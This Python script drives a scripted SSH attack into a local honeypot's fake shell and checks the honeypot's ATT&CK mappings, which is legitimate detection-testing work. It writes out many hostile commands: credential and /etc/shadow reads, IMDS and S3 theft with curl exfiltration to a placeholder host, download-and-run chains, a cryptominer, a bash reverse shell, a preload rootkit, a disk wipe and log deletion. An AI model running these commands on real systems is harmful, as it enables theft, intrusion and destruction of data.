#!/usr/bin/env python3
"""
HydraPoT demo attacker, modelled on documented real-world SSH campaigns.

    python3 attack_demo.py            run the attack (do it twice for an alert)
    python3 attack_demo.py --last     no attack: rule-check the newest session from this machine
    python3 attack_demo.py --check    run it once, then compare each command's expected
                                      ATT&CK technique with what HydraPoT mapped (rule test)

Everything is typed into the honeypot's fake shell and never runs on a real machine.
Hosts are RFC 5737 documentation addresses, keys and wallets are fake.

Behaviour modelled on public write-ups:
  - mdrfckr-style persistence: wipe ~/.ssh, inject a key, chattr +ai authorized_keys
      https://isc.sans.edu/diary/33220  https://habr.com/en/articles/929344
  - Mirai-style downloader chain: wget || curl || tftp, chmod, run, delete
      https://isc.sans.edu/diary/30658
  - Outlaw cryptominer: crontab -r, kill competing miners, modified XMRig, @reboot cron
      https://www.elastic.co/security-labs/outlaw-linux-malware  https://securelist.com/outlaw-botnet/116444/
  - honeypot fingerprinting (/proc/cpuinfo, /proc/self/exe): https://isc.sans.edu/diary/31064
  - raw /dev/tcp download fallback and reverse shell
  - cloud credential abuse (IMDS, aws cli, S3 checkpoint theft, backdoor IAM user): ATT&CK Cloud matrix

"Expected" techniques are my reading of MITRE ATT&CK, not HydraPoT's; a mismatch is a lead
to inspect, not automatically a bug.
"""
import json
import os
import random
import sys
import time
import urllib.request

import paramiko

HOST, PORT, USER, PW = "127.0.0.1", 2223, "root", "admin"
API = "http://127.0.0.1:8052/api/v1"
C2 = "198.51.100.77"


def take_id():
    """Same id for runs within 15 min (so the two sessions match and raise an alert);
    a new id for the next take (so it raises a NEW alert instead of updating an old one)."""
    f = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".take")
    if not os.path.exists(f) or time.time() - os.path.getmtime(f) > 900:
        open(f, "w").write("%04x" % random.randrange(65536))
    return open(f).read().strip()


T = take_id()
KEY = "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEAfakefakefakefakefake mdrfckr"

# (phase, [(command, expected ATT&CK technique or "")])
STEPS = [
    ("recon: fingerprint the box / honeypot", [
        ("whoami", "T1033"),
        ("uname -a", "T1082"),
        ("cat /proc/cpuinfo | grep name | wc -l", "T1082"),
        ("free -m", "T1082"),
        ("ls -la /proc/self/exe", "T1083"),
    ]),
    ("credential theft", [
        ("cat /etc/shadow", "T1003.008"),
        ("cat /home/mlops/.aws/credentials", "T1552.001"),
    ]),
    ("cloud + API key abuse: steal keys, loot the checkpoint bucket", [
        ('env | grep -i -E "key|token|secret|aws"', "T1552.001"),
        ("cat /home/mlops/.huggingface/token", "T1552.001"),
        ("curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/", "T1552.005"),
        ("aws sts get-caller-identity", "T1087.004"),
        ("aws s3 ls s3://nexa-ml-checkpoints/llama3-70b/", "T1619"),
        ("aws s3 cp s3://nexa-ml-checkpoints/llama3-70b/ /tmp/loot --recursive", "T1530"),
        (f"tar czf /tmp/m{T}.tgz /tmp/loot && curl -T /tmp/m{T}.tgz http://{C2}/up", "T1048"),
        ("aws iam create-user --user-name backup-svc", "T1136.003"),
        ("aws iam attach-user-policy --user-name backup-svc --policy-arn arn:aws:iam::aws:policy/AdministratorAccess", "T1098.003"),
    ]),
    ("persistence: mdrfckr-style SSH key", [
        (f'cd ~ && rm -rf .ssh && mkdir .ssh && echo "{KEY}" >> .ssh/authorized_keys && chmod -R go= ~/.ssh', "T1098.004"),
        ("chattr +ai ~/.ssh/authorized_keys", "T1222.002"),
    ]),
    ("download + run: Mirai-style fallback chain", [
        ("cd /tmp", ""),
        (f"wget http://{C2}/sh?t={T} -O sh", "T1105"),
        (f"curl -O http://{C2}/sh?t={T}", "T1105"),
        (f"tftp -g -r sh {C2}", "T1105"),
        (f"/bin/busybox wget http://{C2}/x86 -O x86", "T1105"),
        ("chmod +x sh", "T1222.002"),
        ("./sh mirai.ssh", "T1059.004"),
        ("rm -f sh", "T1070.004"),
    ]),
    ("cryptominer: Outlaw-style", [
        ("crontab -r", "T1053.003"),
        ("pkill -f xmrig", "T1489"),
        (f"mkdir -p /tmp/.x{T} && cd /tmp/.x{T}", ""),
        (f"wget http://{C2}/kswapd0 -O kswapd0", "T1105"),
        ("chmod +x kswapd0", "T1222.002"),
        (f'(crontab -l 2>/dev/null; echo "@reboot /tmp/.x{T}/kswapd0") | crontab -', "T1053.003"),
        ("nohup ./kswapd0 -o stratum+tcp://pool.minexmr.example:4444 -u 4FAKEWALLET --donate-level 1 &", "T1496"),
    ]),
    ("raw TCP download + reverse shell", [
        (f'exec 3<>/dev/tcp/{C2}/80; echo -e "GET /bin HTTP/1.0\\r\\n\\r\\n" >&3; cat <&3 > bin', "T1105"),
        (f"bash -i >& /dev/tcp/{C2}/4444 0>&1", "T1059.004"),
    ]),
    ("bait: read the backup notes, then open the link on the attacker's own laptop", [
        ("cat /home/mlops/admin_backup_notes.txt", ""),
    ]),
    ("lateral movement: scan the cluster, hop to the next GPU node", [
        ("nmap -sn 10.10.0.0/24", "T1046"),
        ("ssh -o StrictHostKeyChecking=no mlops@dgx-h100-03 hostname", "T1021.004"),
    ]),
    ("defense evasion: hide a rootkit, blind the monitoring", [
        ("systemctl stop rsyslog", "T1685"),
        (f"echo /tmp/.x{T}/libhide.so > /etc/ld.so.preload", "T1574.006"),
    ]),
    ("impact: kill the training run, wipe the disk, leave a ransom note", [
        ("pkill -9 -f train.py", "T1489"),
        ("dd if=/dev/zero of=/dev/nvme0n1 bs=1M count=100", "T1485"),
        ("rm -rf /data/checkpoints/llama3-70b", "T1485"),
        ('echo "Your models are encrypted. Pay 40 BTC to restore." > /root/README_RESTORE.txt', ""),
    ]),
    ("cover tracks", [
        ("history -c", "T1070.003"),
        ("rm -rf /var/log/auth.log", "T1070.002"),
        ("ufw disable", "T1562.004"),
    ]),
]


# Which country the canary shows. Default Russia; pick another with  DEMO_PROXY_IP=<ip> python3 attack_demo.py
#   Russia 95.213.255.1 | China 14.215.177.38 | Brazil 200.221.11.101 | Singapore 43.250.192.1 | Germany 46.4.0.1
DEMO_PROXY_IP = os.environ.get("DEMO_PROXY_IP", "95.213.255.1")


def open_bait(text):
    """The attacker pastes the link from the notes into a browser on THEIR machine,
    outside the SSH session: that request reaches the canary with their real address."""
    import re, urllib.request
    m = re.search(r"http://\S+/r/[0-9a-f]+", text)
    if not m:
        return
    print(f"   [attacker's laptop] opening {m.group(0)}")
    req = urllib.request.Request(m.group(0), headers={
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
        "Accept-Language": "en-US,en;q=0.9",
        # demo only: a laptop on this LAN has no country, so pretend a proxy forwarded a foreign address
        "X-Forwarded-For": DEMO_PROXY_IP})
    try:
        urllib.request.urlopen(req, timeout=10).read()
    except OSError as exc:
        print("   bait link not reachable:", exc)


def run(pause):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, PORT, USER, PW, look_for_keys=False, allow_agent=False, timeout=15)
    sh = c.invoke_shell(width=200, height=50)

    def read(wait):
        time.sleep(wait)
        out = b""
        while sh.recv_ready():
            out += sh.recv(65536)
            time.sleep(0.2)
        return out.decode("utf-8", "replace")

    read(2)
    for phase, cmds in STEPS:
        print(f"\n=== {phase} ===")
        for cmd, _ in cmds:
            sh.send(cmd + "\n")
            out = read(pause)
            print(f"$ {cmd}\n{out}"[:700])
            open_bait(out)
    sh.send("exit\n")
    time.sleep(1)
    c.close()


def get(path):
    with urllib.request.urlopen(f"{API}{path}", timeout=20) as r:
        return json.load(r)


def check(started):
    """Compare expected vs mapped for the session this run created."""
    time.sleep(6)
    rows = get(f"/sessions?since={time.strftime('%Y-%m-%d')}&src_ip=127.0.0.1&limit=200").get("items", [])
    rows.sort(key=lambda r: str(r.get("first_seen") or ""), reverse=True)   # newest first
    mine = [s for s in rows if not started or str(s.get("first_seen") or "") >= started]
    if not mine:
        print("\ncould not find the session through the API (is the API on 8052 running?)")
        return
    sid = mine[0].get("session_id") or mine[0].get("id")
    d = get(f"/sessions/{sid}")
    mapped = {c["command"].strip(): c.get("technique_id") or "" for c in d.get("commands", [])}
    print(f"\n=== RULE CHECK: session {sid} ===")
    ok = diff = miss = 0
    for phase, cmds in STEPS:
        for cmd, exp in cmds:
            got = mapped.get(cmd.strip())
            if got is None:
                tag = "not logged"; miss += 1
            elif not exp:
                tag = "-"
            elif got.split(".")[0] == exp.split(".")[0] and (got == exp or "." not in exp or "." not in got):
                tag = "OK"; ok += 1
            else:
                tag = "DIFFERS"; diff += 1
            print(f"  {tag:10} exp {exp or '-':10} got {got or '-':10} {cmd[:62]}")
    print(f"\n  OK {ok}  differs {diff}  not logged {miss}   (expected = my reading of ATT&CK)")
    print("  session severity / detections:", json.dumps(d.get("detections") or d.get("alerts") or "none")[:200])


if __name__ == "__main__":
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    started = time.strftime("%Y-%m-%d %H:%M:%S")
    if "--last" in sys.argv:          # no attack: just check the newest session from this machine
        check(None)
    else:
        run(float(args[0]) if args else 3.0)
        if "--check" in sys.argv:
            check(started)
